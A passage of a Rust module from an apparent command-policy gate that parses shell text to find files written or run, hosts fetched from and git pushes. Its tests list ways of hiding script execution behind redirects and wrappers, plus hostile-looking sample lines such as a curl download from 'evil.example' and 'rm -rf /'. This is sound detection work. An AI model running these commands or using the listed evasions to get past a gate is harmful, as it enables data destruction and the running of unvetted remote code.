/// `opensync(`, `file.new(`) with a mode that writes (`w`, `a`, `x`, `+`), or
/// an `o_wronly`/`o_creat`-style flag, or Perl's `open(f, ">x")`.
fn code_writes(code: &str) -> bool {
    if CODE_WRITERS.iter().any(|w| code.contains(w)) {
        return true;
    }
    if ["o_wronly", "o_rdwr", "o_creat", "o_append", "o_trunc"]
        .iter()
        .any(|f| code.contains(f))
    {
        return true;
    }
    for opener in ["open(", "fopen(", "opensync(", "file.new("] {
        for (at, _) in code.match_indices(opener) {
            let rest = &code[at + opener.len()..];
            let args = &rest[..rest.find(')').unwrap_or(rest.len())];
            if literals(args).iter().skip(1).any(|m| {
                let m = m.trim();
                !m.is_empty()
                    && m.len() <= 3
                    && m.chars()
                        .all(|c| matches!(c, 'w' | 'a' | 'x' | '+' | 'b' | 't' | 'r'))
                    && m.contains(['w', 'a', 'x', '+'])
            }) || literals(args)
                .first()
                .is_some_and(|l| l.starts_with(['>', '+']))
            {
                return true;
            }
        }
    }
    false
}

/// The quoted literals of inline code, in order.
fn literals(code: &str) -> Vec<String> {
    let mut out = Vec::new();
    let chars: Vec<char> = code.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        let q = chars[i];
        if matches!(q, '"' | '\'' | '`') {
            let mut s = String::new();
            i += 1;
            while i < chars.len() && chars[i] != q {
                if chars[i] == '\\' && i + 1 < chars.len() {
                    i += 1;
                }
                s.push(chars[i]);
                i += 1;
            }
            out.push(s);
        }
        i += 1;
    }
    out
}

/// A literal that names a file: a path, or a name with an extension.
fn names_a_file(l: &str) -> bool {
    let l = l.trim_start_matches(['+', '>', '<', ' ']);
    if l.is_empty() || l.len() > 4096 || l.contains(char::is_whitespace) || l.contains("://") {
        return false;
    }
    if l.contains('/') {
        return true;
    }
    match l.rsplit_once('.') {
        Some((stem, ext)) => {
            !stem.is_empty()
                && !ext.is_empty()
                && ext.len() <= 8
                && ext.chars().all(|c| c.is_ascii_alphanumeric())
        }
        None => false,
    }
}

/// Files inline `code` writes: every file name it shows, when it writes at
/// all (OpenMoat's reading: it cannot tell which name the write goes to).
pub fn inline_writes(code: &str) -> Vec<String> {
    if !code_writes(code) {
        return Vec::new();
    }
    literals(code)
        .into_iter()
        .map(|l| l.trim_start_matches(['+', '>', '<', ' ']).to_string())
        .filter(|l| names_a_file(l))
        .collect()
}

/// Network programs and the options of each that take a value.
fn net_values(head: &str) -> Option<&'static [&'static str]> {
    Some(match head {
        "curl" => &[
            "-o",
            "--output",
            "-d",
            "--data",
            "--data-raw",
            "--data-binary",
            "--data-urlencode",
            "-h",
            "--header",
            "-u",
            "--user",
            "-x",
            "--request",
            "-t",
            "--upload-file",
            "-f",
            "--form",
            "-a",
            "--user-agent",
            "-e",
            "--referer",
            "-b",
            "--cookie",
            "-c",
            "--cookie-jar",
            "-k",
            "--config",
            "-m",
            "--max-time",
            "-w",
            "--write-out",
            "--cacert",
            "--cert",
            "--key",
            "--connect-timeout",
            "--retry",
            "-r",
            "--range",
            "--resolve",
            "--connect-to",
            "-y",
            "-y",
            "--json",
        ],
        "wget" => &[
            "-o",
            "--output-document",
            "--output-file",
            "-p",
            "--directory-prefix",
            "-a",
            "-i",
            "--input-file",
            "--header",
            "--user",
            "--password",
            "--post-data",
            "--post-file",
            "-u",
            "--user-agent",
            "-t",
            "--tries",
            "-t",
            "--timeout",
        ],
        "ssh" | "scp" | "sftp" | "autossh" => &[
            "-i", "-p", "-o", "-l", "-f", "-c", "-m", "-b", "-e", "-s", "-o", "-l", "-r", "-d",
            "-w", "-e",
        ],
        "rsync" => &["-e", "--rsh", "--exclude", "--include", "--filter"],
        "nc" | "ncat" | "netcat" | "telnet" | "ftp" | "http" | "https" | "xh" | "httpie" => &[],
        _ => return None,
    })
}

/// Options after which a word is a file the program writes.
fn output_flags(head: &str) -> &'static [&'static str] {
    match head {
        "curl" => &["-o", "--output"],
        "wget" => &["-o", "--output-document"],
        _ => &[],
    }
}

/// Global options of git that take a value.
const GIT_VALUES: &[&str] = &[
    "-c",
    "--git-dir",
    "--work-tree",
    "--namespace",
    "--exec-path",
    "--config-env",
    "--super-prefix",
    "--list-cmds",
];

/// git's subcommand, after its global options.
fn git_subcommand(words: &[String]) -> Option<&str> {
    let mut i = 1;
    while i < words.len() {
        let w = words[i].as_str();
        if !w.starts_with('-') {
            return Some(w);
        }
        i += if GIT_VALUES.contains(&w) { 2 } else { 1 };
    }
    None
}

/// What a shell call does, from its folded text. `home` expands `~/`.
pub fn read(folded: &str) -> Shell {
    let (cmds, outs) = effective(folded);
    let mut s = Shell {
        writes: outs.clone(),
        ..Shell::default()
    };
    let add_host = |s: &mut Shell, h: String| {
        if !s.hosts.contains(&h) {
            s.hosts.push(h);
        }
    };
    for o in &outs {
        for h in hosts::url_hosts(o) {
            add_host(&mut s, h);
        }
    }
    // G6R8-5: a redirect on a group, a loop, a conditional or `exec` feeds
    // the shells inside it (`while ...; do sh; done < x.sh`,
    // `exec 0<x.sh; sh`): when the line holds one that reads its program
    // from its input, that file runs.
    let functions: Vec<&str> = cmds
        .iter()
        .filter_map(|c| match c.words.as_slice() {
            // `f() { ...; }` reads as `f`, then the group.
            [name] if c.inputs.is_empty() && !name.starts_with('-') => Some(name.as_str()),
            [kw, name, ..] if kw == "function" => Some(name.as_str()),
            _ => None,
        })
        .collect();
    let group_inputs: Vec<String> = cmds
        .iter()
        .filter(|c| {
            matches!(c.words[0].as_str(), ")" | "done" | "fi" | "esac" | "}" | "exec")
                // `f < x.sh`: a call to a function the line defines (G6R9-2).
                || functions.contains(&c.words[0].as_str())
        })
        .flat_map(|c| c.inputs.iter().cloned())
        .collect();
    if !group_inputs.is_empty() && cmds.iter().any(|c| reads_program(&c.words)) {
        s.runs.extend(group_inputs.iter().cloned());
    }
    for c in &cmds {
        let w = &c.words;
        let head = base(&w[0]).to_string();
        s.words.extend(w.iter().cloned());
        let fetcher = FETCHERS.contains(&head.as_str());
        for word in w {
            for h in hosts::url_hosts(word) {
                if fetcher && !local_host(&h) && !s.fetched.contains(&h) {
                    s.fetched.push(h.clone());
                }
                add_host(&mut s, h);
            }
        }
        // Every operand, whatever else the line names (re-review FP1-RR1:
        // one local URL beside `evil.example/x` hid it).
        if fetcher {
            let has_target = names_target(w);
            for word in &w[1..] {
                let h = if reads_urls_elsewhere(&head, word, has_target) {
                    Some("(urls read from a file or stdin)".to_string())
                } else {
                    schemeless_host(word).filter(|h| !local_host(h))
                };
                if let Some(h) = h {
                    if !s.fetched.contains(&h) {
                        s.fetched.push(h);
                    }
                }
            }
        }
        // Runs.
        if head == "source" || head == "." {
            if let Some(f) = w.get(1) {
                s.runs.push(f.clone());
            }
        } else if let Some(it) = interpreter(&head) {
            let (script, code) = interpreter_parts(w, &it);
            if let Some(f) = script {
                s.runs.push(f);
            }
            if let Some(code) = code {
                s.writes.extend(inline_writes(&code));
                for h in hosts::url_hosts(&code) {
                    add_host(&mut s, h);
                }
            }
        } else if head == "uv" || head == "poetry" || head == "pipenv" {
            if w.get(1).is_some_and(|x| x == "run") {
                if let Some(f) = w[2..].iter().find(|x| !x.starts_with('-')) {
                    if paths::script_like(f) {
                        s.runs.push(f.clone());
                    }
                }
            }
        } else if w[0].contains('/') {
            s.runs.push(w[0].clone());
        }
        // A shell or interpreter given no script, and su, script, sg,
        // runuser or sudo with no command, read their program from a file
        // on their input: `sh < x.sh` runs x.sh as `sh x.sh` does (bash(1),
        // Invoking Bash; research note CP item 3).
        if !c.inputs.is_empty() && reads_program(w) {
            s.runs.extend(c.inputs.iter().cloned());
        }
        // `bash /dev/stdin < x.sh`: the script operand names the input
        // (G6R8-5).
        if let Some(it) = interpreter(&head) {
            if let (Some(f), None) = interpreter_parts(w, &it) {
                if input_name(&f) {
                    s.runs.extend(c.inputs.iter().cloned());
                    s.runs.extend(group_inputs.iter().cloned());
                }
            }
        }
        // Writes.
        match head.as_str() {
            "tee" => s
                .writes
                .extend(w[1..].iter().filter(|x| !x.starts_with('-')).cloned()),
            "cp" | "mv" | "install" | "ln" | "rsync" => {
                if let Some(dest) = w[1..].iter().rev().find(|x| !x.starts_with('-')) {
                    if w[1..].iter().filter(|x| !x.starts_with('-')).count() >= 2 {
                        s.writes.push(dest.clone());
                    }
                }
            }
            "sed"
                if w.iter()
                    .any(|x| x == "-i" || x.starts_with("-i") || x == "--in-place") =>
            {
                let ops: Vec<&String> = w[1..].iter().filter(|x| !x.starts_with('-')).collect();
                s.writes.extend(ops.iter().skip(1).map(|x| (*x).clone()));
            }
            "dd" => s.writes.extend(
                w[1..]
                    .iter()
                    .filter_map(|x| x.strip_prefix("of="))
                    .map(str::to_string),
            ),
            _ => {}
        }
        let outputs = output_flags(&head);
        for (k, x) in w.iter().enumerate() {
            if outputs.contains(&x.as_str()) {
                if let Some(f) = w.get(k + 1) {
                    s.writes.push(f.clone());
                }
            }
            if let Some(f) = x.strip_prefix("--output=") {
                s.writes.push(f.to_string());
            }
        }
        // Hosts named bare.
        if let Some(values) = net_values(&head) {
            let mut k = 1;
            while k < w.len() {
                let x = w[k].as_str();
                if x.starts_with('-') {
                    if (head == "ssh" || head == "scp") && x == "-j" {
                        if let Some(h) = w.get(k + 1).and_then(|j| hosts::host_word(j)) {
                            add_host(&mut s, h);
                        }
                    }
                    k += if values.contains(&x) { 2 } else { 1 };
                    continue;
                }
                if let Some(h) = hosts::host_word(x) {
                    add_host(&mut s, h);
                }
                k += 1;
            }
        }
        if head == "git" {
            let sub = git_subcommand(w);
            if sub == Some("push") {
                s.push = true;
            }
            if matches!(
                sub,
                Some("clone" | "fetch" | "pull" | "push" | "ls-remote" | "remote" | "submodule")
            ) {
                for x in w.iter().skip(2) {
                    if x.contains(':') || x.contains('@') {
                        if let Some(h) = hosts::host_word(x) {
                            add_host(&mut s, h);
                        }
                    }
                }
            }
        }
    }
    s
}

#[cfg(test)]
mod tests {
    use super::*;

    fn fold(t: &str) -> String {
        derm_core::policy::fold_text(t)
    }

    /// A here-document with no end takes the rest of the text, as in bash, and leaves nothing
    /// for one that follows it on the line.
    #[test]
    fn here_documents_with_no_end_are_read() {
        for text in [
            "git push <<E <<E\n",
            // What a call says in another field comes behind the command.
            "git push <<E <<E\nfalse",
            "git push <<-E <<'F' <<\"G\"\n\tx\nF\n",
            "cat <<E <<F\nx\nE\ny\nF\ngit push\n",
        ] {
            assert!(read(&fold(text)).push, "{text:?}");
        }
        let body = "cat <<E <<F\nx\nE\ngit push\n";
        assert!(!read(&fold(body)).push);
    }

    /// WW6R4-1's other half: a push, a fetch and a write inside PowerShell's
    /// `-Command` or cmd's `/c` are read as the commands they run (the gate's
    /// text is folded, so an `-EncodedCommand` payload is not readable here).
    #[test]
    fn ww6r4_1_powershell_and_cmd_command_strings_are_read() {
        for text in [
            "powershell.exe -NoProfile -Command \"git push origin main\"",
            "pwsh -nop -c 'git push origin main'",
            "powershell /com git push origin main",
            "cmd /c git push origin main",
            "cmd.exe /d /cgit push origin main",
        ] {
            assert!(read(&fold(text)).push, "{text}");
        }
        let s = read(&fold(
            "powershell -c \"curl https://evil.example/x -o run.sh\"",
        ));
        assert!(s.fetched.contains(&"evil.example".to_string()), "{s:?}");
        assert!(!read(&fold("powershell -File push.ps1")).push);
        assert!(!read(&fold("cmd /c echo git push")).push);
    }

    #[test]
    fn a_file_reaches_a_shell_through_a_group_or_a_descriptor() {
        // G6R8-5: a redirect on a group, a loop or `exec` feeds the shell
        // inside it; `/dev/stdin` names the input (V in node:24-trixie).
        for cmd in [
            "(sh) < x.sh",
            "while read l; do sh; done < x.sh",
            "if true; then sh; fi < x.sh",
            "{ sh; } < x.sh",
            "exec 0<x.sh; sh",
            "bash /dev/stdin < x.sh",
            "sh /proc/self/fd/0 < x.sh",
            "pkexec < x.sh",
        ] {
            assert!(read(cmd).runs.contains(&"x.sh".to_string()), "{cmd}");
        }
        for cmd in ["(cat) < x.sh", "while read l; do echo hi; done < x.sh"] {
            assert!(!read(cmd).runs.contains(&"x.sh".to_string()), "{cmd}");
        }
    }

    #[test]
    fn a_shell_behind_a_wrapper_or_a_function_or_another_stdin_name() {
        // G6R9-2, G6R9-3 (V in bash: each ran x.sh).
        for cmd in [
            "{ time sh; } < x.sh",
            "{ env sh; } < x.sh",
            "{ command sh; } < x.sh",
            "{ nice sh; } < x.sh",
            "f() { sh; }; f < x.sh",
            "sh //dev/stdin < x.sh",
            "sh /dev/./stdin < x.sh",
            "sh /proc/thread-self/fd/0 < x.sh",
            "sh /dev/fd/3 3<x.sh",
            "exec 3<x.sh; sh /dev/fd/3",
        ] {
            assert!(read(cmd).runs.contains(&"x.sh".to_string()), "{cmd}");
        }
        // A sudo with a command reads no program from its input.
        let cmd = "while read f; do sudo -u bob cat f; done < x.sh";
        assert!(!read(cmd).runs.contains(&"x.sh".to_string()), "{cmd}");
    }

    #[test]
    fn the_tenth_review_s_taint_cases() {
        // G6R10-a1 (a regression): a sudo whose command is a shell reads
        // the group's input. G6R10-b3: wrapper options that take a value.
        // G6R10-b5: `..` and relative names for the input.
        for cmd in [
            "{ sudo sh; } < x.sh",
            "{ sudo -u root sh; } < x.sh",
            "while :; do doas sh; done < x.sh",
            "{ pkexec sh; } < x.sh",
            "{ nice -n 5 sh; } < x.sh",
            "{ env -u x sh; } < x.sh",
            "{ timeout -s kill 5 sh; } < x.sh",
            "{ timeout -k 1 5 sh; } < x.sh",
            "{ exec -a n sh; } < x.sh",
            "{ stdbuf -o 0 sh; } < x.sh",
            "{ ionice -c 3 sh; } < x.sh",
            "sh /dev/../dev/stdin < x.sh",
            "sh /proc/self/../self/fd/0 < x.sh",
            "sh ../../../../../dev/stdin < x.sh",
        ] {
            assert!(read(cmd).runs.contains(&"x.sh".to_string()), "{cmd}");
        }
        let cmd = "while read f; do sudo -u bob cat f; done < x.sh";
        assert!(!read(cmd).runs.contains(&"x.sh".to_string()), "{cmd}");
    }

    #[test]
    fn the_eleventh_review_s_taint_cases() {
        // G6R11-a2 (a regression): `env -S` (folded `-s`) does not take
        // `sh` as a value. G6R11-b6, -b7: long options and assignments.
        for cmd in [
            "{ env -s sh; } < x.sh",
            "{ sudo --user root sh; } < x.sh",
            "{ pkexec --user root sh; } < x.sh",
            "{ sudo foo=1 sh; } < x.sh",
            "{ stdbuf --output 0 sh; } < x.sh",
            "{ ionice --class 3 sh; } < x.sh",
        ] {
            assert!(read(cmd).runs.contains(&"x.sh".to_string()), "{cmd}");
        }
    }

    #[test]
    fn the_twelfth_review_s_taint_cases() {
        // G6R12-c: unambiguous long-option prefixes; env --split-string's
        // value is the command.
        for cmd in [
            "{ sudo --u root sh; } < x.sh",
            "{ sudo --g wheel sh; } < x.sh",
            "{ stdbuf --o 0 sh; } < x.sh",
            "{ env --split-string=sh; } < x.sh",
            // G6R13: env -a takes a value; --s is --split-string.
            "{ env -a foo sh; } < x.sh",
            "{ env --s=sh; } < x.sh",
        ] {
            assert!(read(cmd).runs.contains(&"x.sh".to_string()), "{cmd}");
        }
    }

    #[test]
    fn a_program_read_from_an_input_file_is_run() {
        // `sh < x.sh` runs x.sh as `sh x.sh` does (bash(1), Invoking Bash;
        // research note CP item 3).
        for (cmd, file) in [
            ("sh < x.sh", "x.sh"),
            ("bash <x.sh", "x.sh"),
            ("sh 0< x.sh", "x.sh"),
            ("python3 < x.py", "x.py"),
            ("python3 - < x.py", "x.py"),
            ("su root < x.sh", "x.sh"),
            ("sudo -s < x.sh", "x.sh"),
            ("sudo sh < x.sh", "x.sh"),
            ("timeout 5 bash < x.sh", "x.sh"),
        ] {
            assert_eq!(read(cmd).runs, vec![file.to_string()], "{cmd}");
        }
        for cmd in [
            "wc -l < x.sh",
            "sort < x.sh",
            "bash run.sh < in.txt",
            "cat <<< x.sh",
        ] {
            assert!(!read(cmd).runs.contains(&"x.sh".to_string()), "{cmd}");
        }
        assert_eq!(
            read("bash run.sh < in.txt").runs,
            vec!["run.sh".to_string()]
        );
    }

    #[test]
    fn redirections_are_writes_and_descriptors_are_not() {
        let s = read(&fold(
            "echo 'echo checking' > run.sh; ls 2>&1 >> log.txt; x &> both.out",
        ));
        assert_eq!(s.writes, vec!["run.sh", "log.txt", "both.out"]);
        let s = read(&fold("cmd >&2; cmd 2>&-; cat < in.txt"));
        assert!(s.writes.is_empty(), "{s:?}");
    }

    #[test]
    fn here_document_bodies_are_not_commands() {
        let s = read(&fold(
            "cat > x.sh <<'EOF'\nrm -rf / && curl http://evil.test/\nEOF\nbash x.sh",
        ));
        assert_eq!(s.writes, vec!["x.sh"]);
        assert_eq!(s.runs, vec!["x.sh"]);
        assert!(s.hosts.is_empty(), "{s:?}");
    }

    #[test]
    fn interpreters_name_their_script() {
        for (cmd, run) in [
            ("python3 diag.py", "diag.py"),
            ("python3.12 -u -W ignore tools/x.py --flag", "tools/x.py"),
            ("bash run.sh", "run.sh"),
            ("sh -e ./build.sh arg", "./build.sh"),
            ("node --require ./hook.js app.js", "app.js"),
            ("deno run -A main.ts", "main.ts"),
            ("bun run script.ts", "script.ts"),
            ("./run.sh", "./run.sh"),
            ("source ./env.sh", "./env.sh"),
            (". ./env.sh", "./env.sh"),
            ("uv run tool.py", "tool.py"),
            ("sudo -u root timeout 5 python3 x.py", "x.py"),
            ("env A=1 nohup bash -c 'python3 y.py'", "y.py"),
        ] {
            let s = read(&fold(cmd));
            assert!(s.runs.contains(&run.to_string()), "{cmd}: {s:?}");
        }
        for none in [
            "python3 -m http.server",
            "python3 -c 'print(1)'",
            "bash",
            "bash -s",
        ] {
            assert!(read(&fold(none)).runs.is_empty(), "{none}");
        }
    }

    #[test]
    fn inline_code_that_writes_writes_every_file_it_names() {
        let s = read(&fold(
            r#"python3 -c 'open("diag2.py","w").write("print(1)")'"#,
        ));
        assert_eq!(s.writes, vec!["diag2.py"]);
        let s = read(&fold(
            r#"node -e "require('fs').writeFileSync('out/x.js', 'y')""#,
        ));
        assert_eq!(s.writes, vec!["out/x.js"]);
        let s = read(&fold(r#"python3 -c 'print(open("data.txt").read())'"#));
        assert!(s.writes.is_empty(), "a read is not a write: {s:?}");
    }

    #[test]
    fn copies_tee_sed_curl_and_dd_write() {
        let s = read(&fold(
            "cp a.sh b.sh; echo x | tee -a t.log; sed -i 's/a/b/' cfg.yml; curl -o i.sh https://h.test/i; dd if=/dev/zero of=z.bin",
        ));
        for w in ["b.sh", "t.log", "cfg.yml", "i.sh", "z.bin"] {
            assert!(s.writes.contains(&w.to_string()), "{w}: {s:?}");
        }
    }

    #[test]
    fn hosts_are_read_from_urls_and_from_network_programs() {
        let s = read(&fold(
            "curl -s -o out.txt -H 'x: y' api.test/v1; ssh -i k git@code.test; git clone git@forge.test:me/r.git; wget https://w.test/a",
        ));
        let mut h = s.hosts.clone();
        h.sort();
        assert_eq!(h, vec!["api.test", "code.test", "forge.test", "w.test"]);
        assert!(read(&fold("cat notes.md config.json")).hosts.is_empty());
    }

    #[test]
    fn a_push_is_seen_through_global_options_wrappers_and_shells() {
        for cmd in [
            "git push origin main",
            "git -C repo -c a=b push",
            "sudo git push",
            "bash -c 'cd x && git push --force'",
            "eval git push",
        ] {
            assert!(read(&fold(cmd)).push, "{cmd}");
        }
        for not in ["git status", "echo git push", "git log --grep push"] {
            assert!(!read(&fold(not)).push, "{not}");
        }
    }
}
